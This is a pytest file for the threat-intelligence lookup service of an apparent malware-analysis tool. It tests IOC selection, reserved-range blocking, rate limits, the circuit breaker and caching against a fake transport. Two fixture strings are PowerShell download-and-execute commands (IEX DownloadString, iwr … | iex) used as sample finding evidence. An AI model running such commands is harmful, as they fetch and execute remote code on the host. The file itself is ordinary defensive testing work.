"""Threat-intelligence selection policy and service (gates, rate limit, breaker, cache).

Everything runs against a fake transport and a fake clock; no network.
"""

from __future__ import annotations

import json
import stat
from dataclasses import replace

from factories import artifact, finding, report

from malscope.config.schema import IntelConfig
from malscope.core.enums import IntelStatus, IntelVerdict, ScoreCategory, Severity
from malscope.core.filetypes import FileType
from malscope.core.models import IOC, IntelResult
from malscope.intel.cache import IntelCache
from malscope.intel.select import lookup_allowed, select_candidates
from malscope.intel.service import IntelService, indicator_verdict, take_intel_keys
from malscope.safety.secrets import SecretValue

V = IntelVerdict
ALL_KEYS = {
    n: SecretValue("secret-" + n, n)
    for n in ("MALSCOPE_VT_API_KEY", "MALSCOPE_ABUSECH_API_KEY", "MALSCOPE_ABUSEIPDB_API_KEY")
}


class FakeClock:
    def __init__(self) -> None:
        self.now = 1000.0
        self.slept: list[float] = []

    def __call__(self) -> float:
        return self.now

    def sleep(self, s: float) -> None:
        self.slept.append(s)
        self.now += s


class FakeTransport:
    """Records calls; answers ``not found`` unless an override matches the URL."""

    def __init__(self, overrides=None, clock: FakeClock | None = None) -> None:
        self.calls: list[tuple[str, str, dict, bytes | None]] = []
        self.overrides = overrides or {}
        self.clock = clock

    def __call__(self, method, url, headers, body, timeout):
        self.calls.append((method, url, dict(headers), body))
        if self.clock is not None:
            self.clock.now += 0.2
        for needle, answer in self.overrides.items():
            if needle in url:
                if isinstance(answer, BaseException):
                    raise answer
                return answer
        if "virustotal" in url:
            return 404, b"{}"
        if "abuseipdb" in url:
            return 200, b'{"data":{"abuseConfidenceScore":0,"totalReports":0}}'
        return 200, b'{"query_status":"no_results"}'


def _service(transport, clock=None, keys=ALL_KEYS, **cfg):
    clock = clock or FakeClock()
    return IntelService(
        IntelConfig(**cfg),
        keys,
        transport=transport,
        cache=IntelCache(None, 0),
        clock=clock,
        sleep=clock.sleep,
    )


def _malicious_report(iocs, *, evidence=("IEX (New-Object Net.WebClient).DownloadString($u)",)):
    fs = [
        finding("F-0001", "SCR-005", severity=Severity.CRITICAL, evidence=list(evidence)),
        finding(
            "F-0002", "STR-001", severity=Severity.INFO, category=ScoreCategory.META, evidence=["x"]
        ),
    ]
    return report(fs, iocs=iocs)


# --------------------------------------------------------------------------- #
# Selection
# --------------------------------------------------------------------------- #
def test_lookup_allowed_blocks_reserved_internal_and_doc_ranges():
    assert lookup_allowed("domain", "update-cdn-check.ru")
    assert lookup_allowed("url", "http://update-cdn-check.ru/a")
    assert lookup_allowed("ipv4", "45.133.1.20")
    for kind, value in [
        ("domain", "c2.example.com"),
        ("domain", "payload.example.invalid"),
        ("domain", "host.test"),
        ("domain", "x.onion"),
        ("url", "http://198.51.100.7/a"),
        ("ipv4", "203.0.113.9"),
        ("ipv4", "10.1.2.3"),
        ("ipv6", "2001:db8::1"),
        ("ipv6", "fe80::1"),
    ]:
        assert not lookup_allowed(kind, value), value
    assert not lookup_allowed("domain", "intranet.corp-example.net", ["corp-example.net"])


def test_selection_policy_network():
    iocs = [
        IOC("url", "http://update-cdn-check.ru/stage2.ps1", "A-0001"),
        IOC("domain", "update-cdn-check.ru", "A-0001"),  # covered by the URL
        IOC("domain", "telemetry-sync.top", "A-0001"),
        IOC("url", "https://learn.microsoft.com/powershell", "A-0001"),  # popular, context only
        IOC("ipv4", "45.133.1.20", "A-0001"),
        IOC("domain", "c2.example.com", "A-0001"),  # reserved
        IOC("email", "ops@evil-test.ru", "A-0001"),  # never looked up
        IOC("hash", "44d88612fea8a8f36de82e1278abb02f", "A-0001"),  # only with the option
    ]
    rep = _malicious_report(iocs)
    cands, not_selected = select_candidates(
        artifacts=rep.artifacts,
        findings=rep.findings,
        iocs=rep.iocs,
        min_severity=Severity.MEDIUM,
        max_hashes=3,
        max_network=5,
    )
    got = [(c.kind, c.value) for c in cands]
    assert got == [
        ("hash", rep.target.sha256_before),
        ("url", "http://update-cdn-check.ru/stage2.ps1"),
        ("domain", "telemetry-sync.top"),
        ("ipv4", "45.133.1.20"),
    ]
    assert cands[0].reason == "submitted file"
    assert cands[1].reason == "in an artifact with a critical finding"
    assert not_selected == len(iocs) - 3


def test_direct_link_ranks_first_and_popular_hosts_need_one():
    iocs = [
        IOC("domain", "telemetry-sync.top", "A-0001"),
        IOC("url", "https://raw.githubusercontent.com/x/y/main/a.ps1", "A-0001"),
    ]
    rep = _malicious_report(
        iocs, evidence=["iwr https://raw.githubusercontent.com/x/y/main/a.ps1 | iex"]
    )
    cands, _ = select_candidates(
        artifacts=rep.artifacts,
        findings=rep.findings,
        iocs=rep.iocs,
        min_severity=Severity.MEDIUM,
        max_hashes=0,
        max_network=1,
    )
    assert [(c.kind, c.reason) for c in cands] == [("url", "SCR-005, critical")]


def test_low_severity_report_looks_up_only_the_file_hash():
    rep = report(
        [finding("F-0001", "GEN-002", severity=Severity.LOW, evidence=["telemetry-sync.top"])],
        iocs=[IOC("domain", "telemetry-sync.top", "A-0001")],
    )
    cands, not_selected = select_candidates(
        artifacts=rep.artifacts,
        findings=rep.findings,
        iocs=rep.iocs,
        min_severity=Severity.MEDIUM,
        max_hashes=3,
        max_network=5,
    )
    assert [c.kind for c in cands] == ["hash"] and not_selected == 1


def test_child_hashes_ranked_by_severity_and_capped():
    rep = _malicious_report([])
    children = (
        artifact("A-0002", name="readme.txt", real_type=FileType.TEXT, depth=1, parent="A-0001"),
        artifact("A-0003", name="a.dll", real_type=FileType.PE_DLL, depth=1, parent="A-0001"),
        artifact("A-0004", name="b.ps1", real_type=FileType.PS1, depth=2, parent="A-0003"),
        artifact("A-0005", name="c.exe", real_type=FileType.PE_EXE, depth=1, parent="A-0001"),
    )
    fs = (
        *rep.findings,
        finding("F-0009", "SCR-012", severity=Severity.HIGH, artifact_id="A-0004"),
    )
    rep = replace(rep, artifacts=(*rep.artifacts, *children), findings=fs)
    cands, _ = select_candidates(
        artifacts=rep.artifacts,
        findings=rep.findings,
        iocs=(),
        min_severity=Severity.MEDIUM,
        max_hashes=3,
        max_network=5,
    )
    assert [c.artifact_id for c in cands] == ["A-0001", "A-0004", "A-0003"]
    assert cands[1].reason == "embedded ps1 with a high finding"


# --------------------------------------------------------------------------- #
# Service
# --------------------------------------------------------------------------- #
def test_gates():
    rep = _malicious_report([])
    t = FakeTransport()
    assert _service(t, enabled=False).run(rep).status is IntelStatus.DISABLED
    assert _service(t).run(rep, disabled=True).status is IntelStatus.DISABLED
    assert _service(t).run(rep, offline=True).status is IntelStatus.OFFLINE
    for tlp in ("red", "amber+strict"):
        assert _service(t).run(replace(rep, tlp=tlp)).status is IntelStatus.TLP_BLOCKED
    none = _service(t, keys={}).run(rep)
    assert none.status is IntelStatus.NO_API_KEYS and "MALSCOPE_VT_API_KEY" in none.reason
    assert _service(t, max_hashes=0).run(rep).status is IntelStatus.NO_CANDIDATES
    assert t.calls == []


def test_full_run_reports_not_found_and_uses_only_configured_providers():
    rep = _malicious_report([IOC("ipv4", "45.133.1.20", "A-0001")])
    t = FakeTransport()
    keys = {"MALSCOPE_VT_API_KEY": ALL_KEYS["MALSCOPE_VT_API_KEY"]}
    ti = _service(t, keys=keys).run(rep)
    assert ti.status is IntelStatus.DONE and ti.providers == ("virustotal",)
    assert [(i.kind, i.verdict) for i in ti.indicators] == [
        ("hash", V.NOT_FOUND),
        ("ipv4", V.NOT_FOUND),
    ]
    assert all("virustotal.com" in url for _, url, _, _ in t.calls)
    assert all(h.get("x-apikey") == "secret-MALSCOPE_VT_API_KEY" for _, _, h, _ in t.calls)


def test_verdict_combines_providers():
    rep = _malicious_report([])
    mb = json.dumps({"query_status": "ok", "data": [{"signature": "AgentTesla"}]}).encode()
    t = FakeTransport({"mb-api": (200, mb)})
    ind = _service(t).run(rep).indicators[0]
    assert ind.verdict is V.MALICIOUS
    assert [(r.source, r.verdict) for r in ind.results] == [
        ("virustotal", V.NOT_FOUND),
        ("malwarebazaar", V.MALICIOUS),
    ]
    assert indicator_verdict([IntelResult("a", V.ERROR), IntelResult("b", V.SKIPPED)]) is V.ERROR
    assert indicator_verdict([IntelResult("a", V.CLEAN), IntelResult("b", V.NOT_FOUND)]) is V.CLEAN


def test_vt_rate_limit_sleeps_and_budget_skips():
    iocs = [IOC("domain", f"host{i}-c2.top", "A-0001") for i in range(5)]
    rep = _malicious_report(iocs)
    clock = FakeClock()
    t = FakeTransport(clock=clock)
    keys = {"MALSCOPE_VT_API_KEY": ALL_KEYS["MALSCOPE_VT_API_KEY"]}
    ti = _service(t, clock, keys=keys, max_network=5, vt_requests_per_minute=4).run(rep)
    assert len(t.calls) == 6 and len(clock.slept) == 1 and 55 < clock.slept[0] <= 61
    assert all(i.verdict is V.NOT_FOUND for i in ti.indicators)
    clock2 = FakeClock()
    t2 = FakeTransport(clock=clock2)
    ti2 = _service(t2, clock2, keys=keys, vt_requests_per_minute=4, max_total_s=30).run(rep)
    skipped = [i for i in ti2.indicators if i.verdict is V.SKIPPED]
    assert len(t2.calls) == 4 and len(skipped) == 2 and clock2.slept == []
    assert skipped[0].results[0].note == "time budget exhausted"


def test_circuit_breaker_after_rejected_key_and_transport_errors():
    rep = _malicious_report([IOC("domain", "telemetry-sync.top", "A-0001")])
    t = FakeTransport({"virustotal": (401, b""), "urlhaus": ConnectionError("x")})
    ti = _service(t).run(rep)
    vt = [r for i in ti.indicators for r in i.results if r.source == "virustotal"]
    assert [r.verdict for r in vt] == [V.ERROR, V.SKIPPED]
    assert vt[1].note == "provider disabled: API key rejected"
    uh = [r for i in ti.indicators for r in i.results if r.source == "urlhaus"]
    assert uh[0].note == "connection failed"
    assert sum("virustotal" in c[1] for c in t.calls) == 1


def test_cache_roundtrip_and_permissions(tmp_path):
    path = tmp_path / "c" / "intel-cache.json"
    wall = [5000.0]
    cache = IntelCache(path, 3600, wall=lambda: wall[0])
    cache.put("domain", "bad.test", IntelResult("virustotal", V.MALICIOUS, 9, 70, "x", "l"))
    cache.put("domain", "err.test", IntelResult("virustotal", V.ERROR, note="timeout"))
    cache.save()
    assert stat.S_IMODE(path.stat().st_mode) == 0o600
    fresh = IntelCache(path, 3600, wall=lambda: wall[0])
    hit = fresh.get("virustotal", "domain", "bad.test")
    assert hit is not None and hit.cached and hit.detections == 9
    assert fresh.get("virustotal", "domain", "err.test") is None
    wall[0] += 3601
    assert fresh.get("virustotal", "domain", "bad.test") is None
    path.write_text("{broken", encoding="utf-8")
    assert IntelCache(path, 3600).get("virustotal", "domain", "bad.test") is None


def test_cached_answers_skip_the_network(tmp_path):
    rep = _malicious_report([])
    cache = IntelCache(tmp_path / "c.json", 3600)
    t = FakeTransport()
    clock = FakeClock()
    svc = IntelService(IntelConfig(), ALL_KEYS, transport=t, cache=cache, clock=clock)
    svc.run(rep)
    first = len(t.calls)
    again = IntelService(
        IntelConfig(), ALL_KEYS, transport=t, cache=IntelCache(tmp_path / "c.json", 3600)
    ).run(rep)
    assert len(t.calls) == first and all(r.cached for r in again.indicators[0].results)


def test_take_intel_keys_removes_variables():
    env = {"MALSCOPE_VT_API_KEY": " vt ", "MALSCOPE_ABUSECH_API_KEY": "", "PATH": "/bin"}
    keys = take_intel_keys(env)
    assert list(keys) == ["MALSCOPE_VT_API_KEY"] and keys["MALSCOPE_VT_API_KEY"].reveal() == "vt"
    assert env == {"PATH": "/bin"}
    assert "vt" not in repr(keys)


def _with_sha(rep, i):
    root = rep.artifacts[0]
    root = replace(root, hashes=replace(root.hashes, sha256=f"{i + 1:064x}"))
    return replace(rep, artifacts=(root, *rep.artifacts[1:]))


def test_rate_limit_and_breaker_span_every_report_of_a_run():
    keys = {"MALSCOPE_VT_API_KEY": ALL_KEYS["MALSCOPE_VT_API_KEY"]}
    clock = FakeClock()
    t = FakeTransport(clock=clock)
    svc = _service(t, clock, keys=keys, vt_requests_per_minute=4)
    for i in range(6):  # six files of a directory scan, one hash lookup each
        svc.run(_with_sha(report([finding("F-0001", "SCR-005", severity=Severity.CRITICAL)]), i))
    assert len(t.calls) == 6 and len(clock.slept) == 1  # the 5th call waited

    t2 = FakeTransport({"virustotal": (429, b"")})
    svc2 = _service(t2, keys=keys)
    for i in range(3):
        svc2.run(_with_sha(report([]), i))
    assert len(t2.calls) == 1
    assert svc2.provider_problems() == {"VirusTotal": "rate limit or quota exceeded"}
